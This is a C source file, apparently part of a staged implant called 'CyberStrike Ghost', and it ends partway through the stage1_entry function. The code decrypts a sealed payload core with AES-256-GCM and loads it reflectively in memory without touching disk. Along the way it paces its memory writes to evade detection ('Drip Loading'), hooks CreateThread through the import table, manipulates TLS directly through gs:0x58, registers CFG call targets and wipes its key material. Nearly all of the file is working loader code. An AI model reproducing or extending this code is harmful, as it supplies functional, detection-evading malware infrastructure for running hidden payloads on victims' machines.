/*
 * CyberStrike Ghost Stage-1 (freestanding x64 PE image, no imports/CRT).
 *
 * Stage-0 maps this PE image into RW memory, applies section protections
 * (RX/RW) and calls stage1_entry(api, req). Stage-1:
 *   1. AES-256-GCM decrypts the sealed Ghost core using the K2 key derived
 *      by Stage-0 (BCrypt function pointers come from api).
 *   2. Reflective-loads the decrypted PE core entirely in memory: maps
 *      headers/sections (Drip Loading chunked writes), applies base
 *      relocations, resolves the import table and eager delay-import table
 *      (loading system DLLs and preserving GetProcAddress semantics), hooks
 *      CreateThread for per-thread static TLS, registers the runtime function
 *      table, initializes TLS and
 *      invokes TLS callbacks, applies W^X section protections, and calls the
 *      core entry point in-process. No temporary executable is written to disk.
 *   3. Wipes decrypted plaintext and key material before returning; on error
 *      the mapped image is wiped and freed.
 *
 * Compile as a freestanding shared PE:
 *   gcc -O2 -s -ffreestanding -fno-stack-protector -fno-asynchronous-unwind-tables \
 *       -fno-ident -fno-builtin -fno-tree-loop-distribute-patterns \
 *       -mno-stack-arg-probe -fPIC -shared -nostdlib -nodefaultlibs \
 *       -Wl,-e,stage1_entry -o stage1.dll stage1.c
 */
#include "../common/ghost_abi.h"

#define CS_MAX_CORE (192ULL << 20)
#define CS_MAX_REFLECT_IMAGE (256ULL << 20)
#define CS_TLS_INDEX 1024u
#ifndef DLL_PROCESS_ATTACH
#define DLL_PROCESS_ATTACH 1u
#define DLL_THREAD_ATTACH 2u
#define DLL_THREAD_DETACH 3u
#define DLL_PROCESS_DETACH 0u
#endif
#define CS_TLS_ARRAY_SLOTS (CS_TLS_INDEX + 1u)
#define CS_TLS_PRESERVE_SLOTS 64u
#define CS_MAX_TLS_BLOCK (1u << 20)
#define CS_MAX_IMPORT_SLOTS 8u

/* Drip Loading: chunked memory writes with an optional inter-chunk pause. */
#ifndef CS_GHOST_DRIP_DELAY_MS
#define CS_GHOST_DRIP_DELAY_MS 0u
#endif
#ifndef CS_GHOST_DRIP_CHUNK_BYTES
#define CS_GHOST_DRIP_CHUNK_BYTES (64u << 10)
#endif

typedef struct ghost_image {
    ULONG size_of_image;
    ULONG size_of_headers;
    ULONG entry_rva;
    ULONG num_dir;
    ULONG dir_rva[16];
    ULONG dir_size[16];
    uint64_t preferred_base;
    WORD num_sections;
    const IMAGE_SECTION_HEADER *sections;
} ghost_image_t;

typedef struct ghost_thread_ctx {
    LPTHREAD_START_ROUTINE start;
    LPVOID param;
} ghost_thread_ctx_t;

static const ghost_stage1_api_t *g_api = NULL;
static unsigned char *g_image_base = NULL;
static ULONG g_image_size = 0;
static unsigned char *g_tls_raw = NULL;
static ULONG g_tls_raw_len = 0;
static ULONG g_tls_zero_len = 0;
static int g_has_tls = 0;
static void *g_tls_callbacks[64];
static ULONG g_tls_callback_count = 0;
/* Main thread TLS state is restored when the core entry returns. */
static void **g_main_tls_old = NULL;
static void **g_main_tls_arr = NULL;
static unsigned char *g_main_tls_block = NULL;
static uint64_t *g_hook_slots[CS_MAX_IMPORT_SLOTS];
static ULONG g_hook_count = 0;

static void cs_zero(volatile unsigned char *p, SIZE_T n) {
    while (n--) *p++ = 0;
}

static void cs_memcopy(void *dst, const void *src, SIZE_T n) {
    unsigned char *d = (unsigned char *)dst;
    const unsigned char *s = (const unsigned char *)src;
    while (n--) *d++ = *s++;
}

static int cs_streq(const char *a, const char *b) {
    while (*a && *b) {
        if (*a != *b) return 0;
        a++;
        b++;
    }
    return *a == *b;
}

static unsigned int cs_rd32(const unsigned char *p) {
    return (unsigned int)p[0] | ((unsigned int)p[1] << 8) | ((unsigned int)p[2] << 16) | ((unsigned int)p[3] << 24);
}

static unsigned short cs_rd16(const unsigned char *p) {
    return (unsigned short)((unsigned int)p[0] | ((unsigned int)p[1] << 8));
}

static uint64_t cs_rd64(const unsigned char *p) {
    return (uint64_t)cs_rd32(p) | ((uint64_t)cs_rd32(p + 4) << 32);
}

/* Reads TEB->ThreadLocalStoragePointer (gs:[0x58]) on x64. */
static HANDLE WINAPI cs_ghost_CreateThread(LPSECURITY_ATTRIBUTES attrs, SIZE_T stack,
                                           LPTHREAD_START_ROUTINE start, LPVOID param,
                                           DWORD flags, LPDWORD tid);

static void **cs_get_tls_array(void) {
    void **p;
    __asm__ volatile ("movq %%gs:0x58, %0" : "=r"(p));
    return p;
}

static void cs_set_tls_array(void **p) {
    __asm__ volatile ("movq %0, %%gs:0x58" : : "r"(p) : "memory");
}

static void cs_copy_drip(void *dst, const void *src, ULONG len) {
    unsigned char *d = (unsigned char *)dst;
    const unsigned char *s = (const unsigned char *)src;
    ULONG off = 0;
    ULONG chunk_max = CS_GHOST_DRIP_CHUNK_BYTES;
    if (chunk_max == 0 || chunk_max > (16u << 20)) chunk_max = (16u << 20);
    while (off < len) {
        ULONG n = len - off > chunk_max ? chunk_max : (len - off);
        cs_memcopy(d + off, s + off, n);
        off += n;
        if (off < len && CS_GHOST_DRIP_DELAY_MS > 0 && g_api && g_api->Sleep) {
            g_api->Sleep(CS_GHOST_DRIP_DELAY_MS);
        }
    }
}

static int cs_gcm_decrypt(const ghost_stage1_api_t *api, const unsigned char *key,
                          const unsigned char *blob, uint64_t blob_len,
                          const unsigned char *aad, ULONG aad_len,
                          unsigned char **out, ULONG *out_len) {
    if (blob_len <= (uint64_t)CS_GHOST_NONCE_LEN + CS_GHOST_TAG_LEN) return 0;
    uint64_t ct64 = blob_len - CS_GHOST_NONCE_LEN - CS_GHOST_TAG_LEN;
    if (ct64 > 0x7fffffffu) return 0;
    ULONG ct_len = (ULONG)ct64;
    const unsigned char *nonce = blob;
    const unsigned char *tag = blob + CS_GHOST_NONCE_LEN;
    const unsigned char *ct = blob + CS_GHOST_NONCE_LEN + CS_GHOST_TAG_LEN;

    BCRYPT_ALG_HANDLE alg = NULL;
    BCRYPT_KEY_HANDLE hkey = NULL;
    int ok = 0;
    if (api->BCryptOpenAlgorithmProvider(&alg, BCRYPT_AES_ALGORITHM, NULL, 0) < 0) goto done;
    if (api->BCryptSetProperty(alg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                               (ULONG)sizeof(BCRYPT_CHAIN_MODE_GCM), 0) < 0) goto done;
    if (api->BCryptGenerateSymmetricKey(alg, &hkey, NULL, 0, (PUCHAR)key, 32, 0) < 0) goto done;

    unsigned char *plain = (unsigned char *)api->VirtualAlloc(NULL, ct_len ? ct_len : 1,
                                                              MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!plain) goto done;
    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO info;
    cs_zero((volatile unsigned char *)&info, sizeof(info));
    info.cbSize = sizeof(info);
    info.dwInfoVersion = BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO_VERSION;
    info.pbNonce = (PUCHAR)nonce;
    info.cbNonce = CS_GHOST_NONCE_LEN;
    info.pbTag = (PUCHAR)tag;
    info.cbTag = CS_GHOST_TAG_LEN;
    info.pbAuthData = (PUCHAR)aad;
    info.cbAuthData = aad_len;
    ULONG got = 0;
    LONG st = api->BCryptDecrypt(hkey, (PUCHAR)ct, ct_len, &info, NULL, 0, plain, ct_len, &got, 0);
    if (st < 0 || got != ct_len) {
        cs_zero(plain, ct_len);
        api->VirtualFree(plain, 0, MEM_RELEASE);
        goto done;
    }
    *out = plain;
    *out_len = got;
    ok = 1;
done:
    if (hkey) api->BCryptDestroyKey(hkey);
    if (alg) api->BCryptCloseAlgorithmProvider(alg, 0);
    return ok;
}

static int cs_parse_image(const unsigned char *buf, ULONG len, ghost_image_t *img) {
    if (len < 0x40 || buf[0] != 'M' || buf[1] != 'Z') return 0;
    ULONG pe = cs_rd32(buf + 0x3c);
    if (pe > len || len - pe < 24) return 0;
    if (buf[pe] != 'P' || buf[pe + 1] != 'E' || buf[pe + 2] != 0 || buf[pe + 3] != 0) return 0;
    WORD machine = cs_rd16(buf + pe + 4);
    WORD nsec = cs_rd16(buf + pe + 6);
    WORD opt_size = cs_rd16(buf + pe + 20);
    if (machine != 0x8664 || nsec == 0 || nsec > 96 || opt_size < 112) return 0;
    ULONG opt = pe + 24;
    if ((uint64_t)opt + opt_size > len) return 0;
    if (cs_rd16(buf + opt) != 0x20b) return 0;
    ULONG image_size = cs_rd32(buf + opt + 56);
    ULONG headers_size = cs_rd32(buf + opt + 60);
    ULONG num_dir = cs_rd32(buf + opt + 108);
    if (image_size < 0x1000 || image_size > CS_MAX_REFLECT_IMAGE || headers_size < opt + opt_size ||
        headers_size > len || headers_size > image_size) return 0;
    if (num_dir > 16) num_dir = 16;
    if (opt + 112 + num_dir * 8 > opt + opt_size) return 0;
    const IMAGE_SECTION_HEADER *secs = (const IMAGE_SECTION_HEADER *)(buf + opt + opt_size);
    if ((const unsigned char *)(secs + nsec) > buf + headers_size) return 0;
    img->size_of_image = image_size;
    img->size_of_headers = headers_size;
    img->entry_rva = cs_rd32(buf + opt + 16);
    if (img->entry_rva == 0 || img->entry_rva >= image_size) return 0;
    img->preferred_base = cs_rd64(buf + opt + 24);
    img->num_dir = num_dir;
    for (ULONG i = 0; i < 16; i++) {
        img->dir_rva[i] = 0;
        img->dir_size[i] = 0;
    }
    for (ULONG i = 0; i < num_dir; i++) {
        img->dir_rva[i] = cs_rd32(buf + opt + 112 + i * 8);
        img->dir_size[i] = cs_rd32(buf + opt + 112 + i * 8 + 4);
    }
    img->num_sections = nsec;
    img->sections = secs;
    for (WORD i = 0; i < nsec; i++) {
        ULONG va = secs[i].VirtualAddress;
        ULONG raw_size = secs[i].SizeOfRawData;
        ULONG raw_ptr = secs[i].PointerToRawData;
        ULONG vsize = secs[i].Misc.VirtualSize;
        ULONG map_size = vsize > raw_size ? vsize : raw_size;
        if (va >= image_size || map_size > image_size - va) return 0;
        if (raw_size > 0 && (raw_ptr > len || raw_size > len - raw_ptr)) return 0;
        DWORD ch = secs[i].Characteristics;
        if ((ch & IMAGE_SCN_MEM_EXECUTE) && (ch & IMAGE_SCN_MEM_WRITE)) return 0;
    }
    return 1;
}

static DWORD cs_section_protect(DWORD ch) {
    int exec = (ch & IMAGE_SCN_MEM_EXECUTE) != 0;
    int write = (ch & IMAGE_SCN_MEM_WRITE) != 0;
    if (exec && write) return 0;
    if (exec) return PAGE_EXECUTE_READ;
    if (write) return PAGE_READWRITE;
    return PAGE_READONLY;
}

static int cs_apply_relocations(unsigned char *base, ULONG image_size,
                                const ghost_image_t *img, uint64_t delta) {
    if (delta == 0) return 1;
    if (img->num_dir <= IMAGE_DIRECTORY_ENTRY_BASERELOC) return 0;
    ULONG rva = img->dir_rva[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    ULONG size = img->dir_size[IMAGE_DIRECTORY_ENTRY_BASERELOC];
    if (rva == 0 || size == 0) return 0;
    if (rva > image_size || size > image_size - rva) return 0;
    ULONG off = 0;
    while (off + 8 <= size) {
        const unsigned char *block = base + rva + off;
        ULONG page = cs_rd32(block);
        ULONG block_size = cs_rd32(block + 4);
        if (block_size < 8 || block_size > size - off) return 0;
        ULONG count = (block_size - 8) / 2;
        for (ULONG i = 0; i < count; i++) {
            WORD entry = cs_rd16(block + 8 + i * 2);
            WORD type = (WORD)(entry >> 12);
            ULONG r = page + (entry & 0x0fff);
            if (type == 0) continue;
            if (r >= image_size) return 0;
            if (type == 10) { /* IMAGE_REL_BASED_DIR64 */
                if (image_size - r < 8) return 0;
                uint64_t v = cs_rd64(base + r);
                v += delta;
                *(uint64_t *)(base + r) = v;
            } else if (type == 3) { /* IMAGE_REL_BASED_HIGHLOW */
                if (image_size - r < 4) return 0;
                ULONG v = cs_rd32(base + r);
                v = (ULONG)(v + (ULONG)delta);
                *(ULONG *)(base + r) = v;
            } else {
                return 0;
            }
        }
        off += block_size;
    }
    return 1;
}

static int cs_section_bounds(const ghost_image_t *img, ULONG rva, ULONG need) {
    return rva < img->size_of_image && need <= img->size_of_image - rva;
}

static int cs_resolve_imports(unsigned char *base, const ghost_image_t *img) {
    if (img->num_dir <= IMAGE_DIRECTORY_ENTRY_IMPORT) return 1;
    ULONG dir_rva = img->dir_rva[IMAGE_DIRECTORY_ENTRY_IMPORT];
    ULONG dir_size = img->dir_size[IMAGE_DIRECTORY_ENTRY_IMPORT];
    if (dir_rva == 0) return 1;
    if (!cs_section_bounds(img, dir_rva, dir_size)) return 0;
    if (dir_size < 20) return 1;
    for (ULONG i = 0; i < dir_size / 20; i++) {
        const unsigned char *desc = base + dir_rva + i * 20;
        ULONG oft = cs_rd32(desc);
        ULONG name_rva = cs_rd32(desc + 12);
        ULONG ft = cs_rd32(desc + 16);
        if (oft == 0 && name_rva == 0 && ft == 0) return 1;
        if (name_rva == 0 || ft == 0) return 0;
        if (name_rva >= img->size_of_image) return 0;
        const char *dll = (const char *)(base + name_rva);
        /* Bound DLL name scan to the image end. */
        ULONG max_name = img->size_of_image - name_rva;
        ULONG nlen = 0;
        while (nlen < max_name && dll[nlen]) nlen++;
        if (nlen == 0 || nlen >= 260) return 0;
        HMODULE mod = g_api->LoadLibraryA(dll);
        if (!mod) return 0;
        ULONG thunk = oft ? oft : ft;
        for (ULONG j = 0; j < 8192; j++) {
            if (!cs_section_bounds(img, thunk, (j + 1) * 8)) return 0;
            uint64_t ent = cs_rd64(base + thunk + j * 8);
            if (ent == 0) break;
            FARPROC proc = NULL;
            const char *import_name = NULL;
            if (ent & (1ULL << 63)) {
                proc = g_api->GetProcAddress(mod, (LPCSTR)(uintptr_t)(ent & 0xffff));
            } else {
                ULONG nr = (ULONG)ent;
                if (nr >= img->size_of_image || img->size_of_image - nr < 3) return 0;
                const char *nm = (const char *)(base + nr + 2);
                ULONG rem = img->size_of_image - nr - 2;
                ULONG nl = 0;
                while (nl < rem && nm[nl]) nl++;
                if (nl == 0 || nl >= 512) return 0;
                proc = g_api->GetProcAddress(mod, nm);
                import_name = nm;
            }
            if (!proc) return 0;
            if (!cs_section_bounds(img, ft, (j + 1) * 8)) return 0;
            uint64_t *slot = (uint64_t *)(base + ft + j * 8);
            *slot = (uint64_t)(uintptr_t)proc;
            if (import_name && cs_streq(import_name, "CreateThread") && g_api->CreateThread &&
                g_hook_count < CS_MAX_IMPORT_SLOTS) {
                g_hook_slots[g_hook_count++] = slot;
            }
        }
    }
    return 1;
}

/* Eagerly resolves IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT (RVA-based descriptors)
 * and fills each delay IAT slot so the core never needs __delayLoadHelper2. */
static int cs_resolve_delay_imports(unsigned char *base, const ghost_image_t *img) {
    if (img->num_dir <= IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT) return 1;
    ULONG dir_rva = img->dir_rva[IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT];
    ULONG dir_size = img->dir_size[IMAGE_DIRECTORY_ENTRY_DELAY_IMPORT];
    if (dir_rva == 0 || dir_size == 0) return 1;
    if (!cs_section_bounds(img, dir_rva, dir_size)) return 0;
    if (dir_size < 32) return 0;
    ULONG count = dir_size / 32;
    for (ULONG i = 0; i < count; i++) {
        const unsigned char *desc = base + dir_rva + i * 32;
        ULONG attrs = cs_rd32(desc);
        ULONG name_rva = cs_rd32(desc + 4);
        ULONG hmod_rva = cs_rd32(desc + 8);
        ULONG iat_rva = cs_rd32(desc + 12);
        ULONG int_rva = cs_rd32(desc + 16);
        if (attrs == 0 && name_rva == 0 && hmod_rva == 0 && iat_rva == 0 && int_rva == 0) break;
        if ((attrs & 1u) == 0) return 0; /* only dlattrRva descriptors supported */
        if (name_rva == 0 || iat_rva == 0 || int_rva == 0) return 0;
        if (name_rva >= img->size_of_image) return 0;
        const char *dll = (const char *)(base + name_rva);
        ULONG max_name = img->size_of_image - name_rva;
        ULONG nlen = 0;
        while (nlen < max_name && dll[nlen]) nlen++;
        if (nlen == 0 || nlen >= 260) return 0;
        HMODULE mod = g_api->LoadLibraryA(dll);
        if (!mod) return 0;
        if (hmod_rva != 0) {
            if (!cs_section_bounds(img, hmod_rva, sizeof(void *))) return 0;
            *(uint64_t *)(base + hmod_rva) = (uint64_t)(uintptr_t)mod;
        }
        for (ULONG j = 0; j < 8192; j++) {
            if (!cs_section_bounds(img, int_rva, (j + 1) * 8) ||
                !cs_section_bounds(img, iat_rva, (j + 1) * 8)) return 0;
            uint64_t ent = cs_rd64(base + int_rva + j * 8);
            if (ent == 0) break;
            FARPROC proc = NULL;
            const char *import_name = NULL;
            if (ent & (1ULL << 63)) {
                proc = g_api->GetProcAddress(mod, (LPCSTR)(uintptr_t)(ent & 0xffff));
            } else {
                if (ent > 0xffffffffULL) return 0;
                ULONG nr = (ULONG)ent;
                if (nr >= img->size_of_image || img->size_of_image - nr < 3) return 0;
                const char *nm = (const char *)(base + nr + 2);
                ULONG rem = img->size_of_image - nr - 2;
                ULONG nl = 0;
                while (nl < rem && nm[nl]) nl++;
                if (nl == 0 || nl >= 512) return 0;
                proc = g_api->GetProcAddress(mod, nm);
                import_name = nm;
            }
            if (!proc) return 0;
            uint64_t *slot = (uint64_t *)(base + iat_rva + j * 8);
            *slot = (uint64_t)(uintptr_t)proc;
            if (import_name && cs_streq(import_name, "CreateThread") && g_api->CreateThread &&
                g_hook_count < CS_MAX_IMPORT_SLOTS) {
                g_hook_slots[g_hook_count++] = slot;
            }
        }
    }
    return 1;
}

static void cs_apply_hooks(void) {
    for (ULONG i = 0; i < g_hook_count; i++) {
        if (g_hook_slots[i]) {
            *g_hook_slots[i] = (uint64_t)(uintptr_t)&cs_ghost_CreateThread;
        }
    }
}

typedef struct ghost_tls_state {
    void **old_arr;
    void **arr;
    unsigned char *block;
} ghost_tls_state_t;

static int cs_alloc_tls_state(ghost_tls_state_t *st) {
    cs_zero((volatile unsigned char *)st, sizeof(*st));
    st->old_arr = cs_get_tls_array();
    SIZE_T bytes = CS_TLS_ARRAY_SLOTS * sizeof(void *);
    void **arr = (void **)g_api->VirtualAlloc(NULL, bytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!arr) return 0;
    if (st->old_arr) {
        MEMORY_BASIC_INFORMATION mbi;
        cs_zero((volatile unsigned char *)&mbi, sizeof(mbi));
        if (g_api->VirtualQuery(st->old_arr, &mbi, sizeof(mbi)) && mbi.State == MEM_COMMIT) {
            uintptr_t base_addr = (uintptr_t)st->old_arr;
            uintptr_t region_base = (uintptr_t)mbi.BaseAddress;
            if (region_base <= base_addr) {
                SIZE_T end = region_base + mbi.RegionSize;
                SIZE_T avail = end > base_addr ? end - base_addr : 0;
                SIZE_T slots = avail / sizeof(void *);
                if (slots > CS_TLS_PRESERVE_SLOTS) slots = CS_TLS_PRESERVE_SLOTS;
                for (SIZE_T i = 0; i < slots; i++) arr[i] = st->old_arr[i];
            }
        }
    }
    st->arr = arr;
    return 1;
}

static int cs_setup_thread_tls(ghost_tls_state_t *st) {
    if (!cs_alloc_tls_state(st)) return 0;
    ULONG total = g_tls_raw_len + g_tls_zero_len;
    if (total == 0) total = 8;
    if (total > CS_MAX_TLS_BLOCK) {
        g_api->VirtualFree(st->arr, 0, MEM_RELEASE);
        st->arr = NULL;
        return 0;
    }
    unsigned char *block = (unsigned char *)g_api->VirtualAlloc(
        NULL, total, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!block) {
        g_api->VirtualFree(st->arr, 0, MEM_RELEASE);
        st->arr = NULL;
        return 0;
    }
    if (g_tls_raw && g_tls_raw_len > 0) cs_memcopy(block, g_tls_raw, g_tls_raw_len);
    st->block = block;
    st->arr[CS_TLS_INDEX] = block;
    cs_set_tls_array(st->arr);
    return 1;
}

static void cs_restore_thread_tls(ghost_tls_state_t *st) {
    if (!st->arr) return;
    cs_set_tls_array(st->old_arr);
    if (st->block) g_api->VirtualFree(st->block, 0, MEM_RELEASE);
    g_api->VirtualFree(st->arr, 0, MEM_RELEASE);
    st->old_arr = NULL;
    st->arr = NULL;
    st->block = NULL;
}

static void cs_call_tls_callbacks(DWORD reason) {
    for (ULONG i = 0; i < g_tls_callback_count; i++) {
        if (g_tls_callbacks[i]) {
            void (*cb)(PVOID, DWORD, PVOID) = (void (*)(PVOID, DWORD, PVOID))g_tls_callbacks[i];
            cb((PVOID)g_image_base, reason, NULL);
        }
    }
}

static DWORD WINAPI cs_ghost_thread_entry(LPVOID raw) {
    ghost_thread_ctx_t *ctx = (ghost_thread_ctx_t *)raw;
    if (!ctx) return 1;
    LPTHREAD_START_ROUTINE start = ctx->start;
    LPVOID param = ctx->param;
    if (g_api && g_api->VirtualFree) g_api->VirtualFree(ctx, 0, MEM_RELEASE);
    ghost_tls_state_t tls_state;
    cs_zero((volatile unsigned char *)&tls_state, sizeof(tls_state));
    int have_tls = 0;
    if (g_has_tls) {
        if (!cs_setup_thread_tls(&tls_state)) return 1;
        have_tls = 1;
        cs_call_tls_callbacks(DLL_THREAD_ATTACH);
    }
    DWORD ret = start ? start(param) : 0;
    if (have_tls) {
        cs_call_tls_callbacks(DLL_THREAD_DETACH);
        cs_restore_thread_tls(&tls_state);
    }
    return ret;
}

/* IAT hook installed for kernel32!CreateThread in the reflective core. Every
 * new thread receives its own extended static TLS array + TLS data block so
 * native TLS access (`gs:[0x58]`) remains valid on tokio/std worker threads. */
static HANDLE WINAPI cs_ghost_CreateThread(LPSECURITY_ATTRIBUTES attrs, SIZE_T stack,
                                           LPTHREAD_START_ROUTINE start, LPVOID param,
                                           DWORD flags, LPDWORD tid) {
    if (!g_api || !g_api->CreateThread) return NULL;
    if (!g_has_tls) return g_api->CreateThread(attrs, stack, start, param, flags, tid);
    ghost_thread_ctx_t *ctx = (ghost_thread_ctx_t *)g_api->VirtualAlloc(
        NULL, sizeof(ghost_thread_ctx_t), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!ctx) return NULL;
    ctx->start = start;
    ctx->param = param;
    HANDLE h = g_api->CreateThread(attrs, stack, cs_ghost_thread_entry, ctx, flags, tid);
    if (!h) g_api->VirtualFree(ctx, 0, MEM_RELEASE);
    return h;
}

static int cs_setup_image_tls(unsigned char *base, const ghost_image_t *img) {
    g_has_tls = 0;
    if (img->num_dir <= IMAGE_DIRECTORY_ENTRY_TLS) return 1;
    ULONG rva = img->dir_rva[IMAGE_DIRECTORY_ENTRY_TLS];
    ULONG size = img->dir_size[IMAGE_DIRECTORY_ENTRY_TLS];
    if (rva == 0 || size == 0) return 1;
    if (!cs_section_bounds(img, rva, sizeof(IMAGE_TLS_DIRECTORY64))) return 0;
    const IMAGE_TLS_DIRECTORY64 *dir = (const IMAGE_TLS_DIRECTORY64 *)(base + rva);
    uintptr_t start = (uintptr_t)dir->StartAddressOfRawData;
    uintptr_t end = (uintptr_t)dir->EndAddressOfRawData;
    uintptr_t index_ptr = (uintptr_t)dir->AddressOfIndex;
    if (start && end && end > start) {
        if (start < (uintptr_t)base || end > (uintptr_t)base + img->size_of_image) return 0;
        uint64_t len = (uint64_t)(end - start);
        if (len > CS_MAX_TLS_BLOCK) return 0;
        g_tls_raw = (unsigned char *)start;
        g_tls_raw_len = (ULONG)len;
    } else {
        g_tls_raw = NULL;
        g_tls_raw_len = 0;
    }
    uint32_t zero = (uint32_t)dir->SizeOfZeroFill;
    if ((uint64_t)g_tls_raw_len + zero > CS_MAX_TLS_BLOCK) return 0;
    g_tls_zero_len = zero;
    if (index_ptr < (uintptr_t)base || index_ptr + 4 > (uintptr_t)base + img->size_of_image) return 0;
    *(DWORD *)index_ptr = CS_TLS_INDEX;
    uintptr_t cbs = (uintptr_t)dir->AddressOfCallBacks;
    g_tls_callback_count = 0;
    if (cbs >= (uintptr_t)base && cbs + sizeof(void *) <= (uintptr_t)base + img->size_of_image) {
        const void *const *list = (const void *const *)cbs;
        for (ULONG i = 0; i < 64; i++) {
            uintptr_t cb = (uintptr_t)list[i];
            if (cb == 0) break;
            g_tls_callbacks[g_tls_callback_count++] = (void *)cb;
        }
    }
    g_has_tls = 1;
    ghost_tls_state_t st;
    if (!cs_setup_thread_tls(&st)) {
        g_has_tls = 0;
        return 0;
    }
    g_main_tls_old = st.old_arr;
    g_main_tls_arr = st.arr;
    g_main_tls_block = st.block;
    return 1;
}

static void cs_register_exceptions(unsigned char *base, const ghost_image_t *img) {
    if (img->num_dir <= IMAGE_DIRECTORY_ENTRY_EXCEPTION) return;
    ULONG rva = img->dir_rva[IMAGE_DIRECTORY_ENTRY_EXCEPTION];
    ULONG size = img->dir_size[IMAGE_DIRECTORY_ENTRY_EXCEPTION];
    if (rva == 0 || size < 12 || !cs_section_bounds(img, rva, size)) return;
    HMODULE ntdll = g_api->LoadLibraryA("ntdll.dll");
    if (!ntdll) return;
    FARPROC p = g_api->GetProcAddress(ntdll, "RtlAddFunctionTable");
    if (!p) return;
    typedef unsigned char (WINAPI *add_fn_t)(void *, DWORD, uint64_t);
    add_fn_t add_fn = (add_fn_t)p;
    add_fn((void *)(base + rva), size / 12, (uint64_t)(uintptr_t)base);
}

static int cs_va_to_rva(uint64_t value, const ghost_image_t *img, unsigned char *base, ULONG *out) {
    uint64_t loaded = (uint64_t)(uintptr_t)base;
    if (value >= loaded && value - loaded < (uint64_t)img->size_of_image) {
        *out = (ULONG)(value - loaded);
        return 1;
    }
    if (value >= img->preferred_base && value - img->preferred_base < (uint64_t)img->size_of_image) {
        *out = (ULONG)(value - img->preferred_base);
        return 1;
    }
    if (value < (uint64_t)img->size_of_image) {
        *out = (ULONG)value;
        return 1;
    }
    return 0;
}

/* Best-effort CFG registration for reflectively loaded images: parse the
 * Load Config guard CF function table and mark entries as valid indirect call
 * targets via SetProcessValidCallTargets. CET return protection needs no
 * loader action here; exception/unwind tables are already registered through
 * RtlAddFunctionTable (cs_register_exceptions). */
static void cs_register_cfg(unsigned char *base, const ghost_image_t *img) {
    if (img->num_dir <= IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG) return;
    ULONG rva = img->dir_rva[IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG];
    ULONG size = img->dir_size[IMAGE_DIRECTORY_ENTRY_LOAD_CONFIG];
    if (rva == 0 || size < 148 || !cs_section_bounds(img, rva, 148)) return;
    const unsigned char *lc = base + rva;
    uint64_t table_va = cs_rd64(lc + 128);
    uint64_t count64 = cs_rd64(lc + 136);
    ULONG flags = cs_rd32(lc + 144);
    if ((flags & 0x500u) != 0x500u) return;
    if (table_va == 0 || count64 == 0 || count64 > 65536) return;
    ULONG table_rva = 0;
    if (!cs_va_to_rva(table_va, img, base, &table_rva)) return;
    ULONG stride = 4u + ((flags >> 28) & 0xFu);
    if (stride < 4u || stride > 16u) return;
    if (!cs_section_bounds(img, table_rva, 4)) return;
    ULONG max_count = (img->size_of_image - table_rva) / stride;
    if (count64 > (uint64_t)max_count) count64 = (uint64_t)max_count;
    if (count64 == 0) return;
    ULONG count = (ULONG)count64;
    HMODULE k32 = g_api->LoadLibraryA("kernel32.dll");
    if (!k32) return;
    FARPROC p = g_api->GetProcAddress(k32, "SetProcessValidCallTargets");
    if (!p) return;
    typedef BOOL (WINAPI *cs_set_targets_t)(HANDLE, PVOID, SIZE_T, ULONG, void *);
    cs_set_targets_t set_targets = (cs_set_targets_t)p;
    typedef struct { uint64_t offset; uint64_t flags; } cs_cfg_target_t;
    ULONG bytes = count * (ULONG)sizeof(cs_cfg_target_t);
    if (bytes / (ULONG)sizeof(cs_cfg_target_t) != count) return;
    cs_cfg_target_t *targets = (cs_cfg_target_t *)g_api->VirtualAlloc(
        NULL, bytes, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!targets) return;
    ULONG n = 0;
    for (ULONG i = 0; i < count; i++) {
        ULONG frva = cs_rd32(base + table_rva + i * stride);
        if (frva == 0 || frva >= img->size_of_image) continue;
        targets[n].offset = (uint64_t)frva;
        targets[n].flags = 1; /* CFG_CALL_TARGET_VALID */
        n++;
    }
    if (n > 0) {
        set_targets(g_api->GetCurrentProcess(), (PVOID)base, (SIZE_T)img->size_of_image, n, targets);
    }
    g_api->VirtualFree(targets, 0, MEM_RELEASE);
}

static void cs_cleanup_image(unsigned char *base, ULONG size) {
    if (!base) return;
    DWORD old = 0;
    if (size > 0) g_api->VirtualProtect(base, size, PAGE_READWRITE, &old);
    cs_zero(base, size);
    g_api->VirtualFree(base, 0, MEM_RELEASE);
}

__declspec(dllexport) int stage1_entry(const ghost_stage1_api_t *api, const ghost_stage1_request_t *req) {
    if (!api || !req || !req->core_blob || !req->core_key) return 1;
    g_api = api;
    g_image_base = NULL;
    g_image_size = 0;
    g_has_tls = 0;
    g_hook_count = 0;
    if (req->core_len <= (uint64_t)CS_GHOST_NONCE_LEN + CS_GHOST_TAG_LEN || req->core_len > CS_MAX_CORE) return 1;

    unsigned char *plain = NULL;
    ULONG plain_len = 0;
    if (!cs_gcm_decrypt(api, req->core_key, req->core_blob, req->core_len,
                        (const unsigned char *)CS_GHOST_AAD_CORE,
                        (ULONG)(sizeof(CS_GHOST_AAD_CORE) - 1), &plain, &plain_len)) {
        return 2;
    }
    ghost_image_t img;
    cs_zero((volatile unsigned char *)&img, sizeof(img));
    if (!cs_parse_image(plain, plain_len, &img)) {
        cs_zero(plain, plain_len);
        api->VirtualFree(plain, 0, MEM_RELEASE);
        return 3;
    }

    unsigned char *base = (unsigned char *)api->VirtualAlloc(
        (LPVOID)(uintptr_t)img.preferred_base, img.size_of_image,
        MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!base) {
        base = (unsigned char *)api->VirtualAlloc(NULL, img.size_of_image,
                                                  MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    }
    if (!base) {
        cs_zero(plain, plain_len);
        api->VirtualFree(plain, 0, MEM_RELEASE);
        return 4;
    }

    int ok = 0;
    /* Map headers and sections with Drip Loading chunked writes. */
    cs_copy_drip(base, plain, img.size_of_headers);
